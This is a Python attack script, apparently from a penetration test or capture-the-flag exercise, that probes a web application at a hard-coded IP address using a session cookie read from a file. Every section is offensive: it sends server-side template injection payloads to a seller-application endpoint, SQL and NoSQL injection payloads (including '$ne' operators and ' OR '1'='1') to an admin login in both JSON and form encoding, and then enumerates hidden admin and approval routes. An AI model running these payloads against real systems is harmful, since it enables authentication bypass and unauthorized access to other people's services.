import json, urllib.request, urllib.error, urllib.parse, time
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def req(path, data=None, headers=None, method=None, timeout=25, ctype='application/json'):
    h={"User-Agent":UA,"Cookie":"lsid="+lsid}
    if data is not None and ctype: h["Content-Type"]=ctype
    if headers: h.update(headers)
    r=urllib.request.Request(B+path, data=data, headers=h, method=method or ("POST" if data else "GET"))
    time.sleep(0.45)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp: return resp.status, resp.read().decode('utf8','replace')
    except urllib.error.HTTPError as e: return e.code, e.read().decode('utf8','replace')
    except Exception as e: return -1, str(e)

# 1) marker + SSTI in apply
payloads = [
 ("marker", {"store":"MARKERSTORE4711","profile":{"description":"DESC4711"}}),
 ("ssti1", {"store":"SSTISTORE","profile":{"description":"{{7*7}}"}}),
 ("ssti2", {"store":"{{7*7}}","profile":{"description":"x"}}),
 ("ssti3", {"store":"SSTI3","profile":{"description":"${7*7} <%= 7*7 %> {7*7} #{7*7}"}}),
]
for name,p in payloads:
    st,b=req('/api/seller/apply', json.dumps(p).encode())
    print("apply",name,st,b[:120])
# check echo on pages
for path in ['/seller','/account','/']:
    st,b=req(path)
    print("page",path,st,"marker" if "MARKERSTORE4711" in b else "-", "DESC4711" if "DESC4711" in b else "-", "49-ssti" if ("49" in b and path!='/') else "")
# 2) admin login injections
inj = [
  ("sql1", {"user":"admin' --","pass":"x"}),
  ("sql2", {"user":"admin","pass":"' OR '1'='1"}),
  ("sql3", {"user":"' OR 1=1 --","pass":"x"}),
  ("sql4", {"user":"admin\"--","pass":"x"}),
  ("nosql1", {"user":{"$ne":None},"pass":{"$ne":None}}),
  ("nosql2", {"user":"admin","pass":{"$ne":"x"}}),
  ("nulls", {"user":None,"pass":None}),
  ("bool", {"user":True,"pass":True}),
]
for name,p in inj:
    st,b=req('/api/admin/login', json.dumps(p).encode())
    print("admin",name,st,b[:120])
# form-encoded sqlis
for u,p in [("admin' --","x"),("' OR '1'='1","x"),("admin","' OR '1'='1")]:
    body=urllib.parse.urlencode({"user":u,"pass":p}).encode()
    st,b=req('/api/admin/login', body, ctype='application/x-www-form-urlencoded')
    print("admin-form",repr(u),repr(p),st,b[:120])
# 3) review-related routes
for path in ['/api/seller/applications','/api/seller/approve','/api/seller/review','/api/seller/activate','/api/applications','/api/admin/applications','/api/admin/approve','/api/staff/approve']:
    st,b=req(path, b'{}')
    print("route",path,st,b[:80].replace('\n',' '))
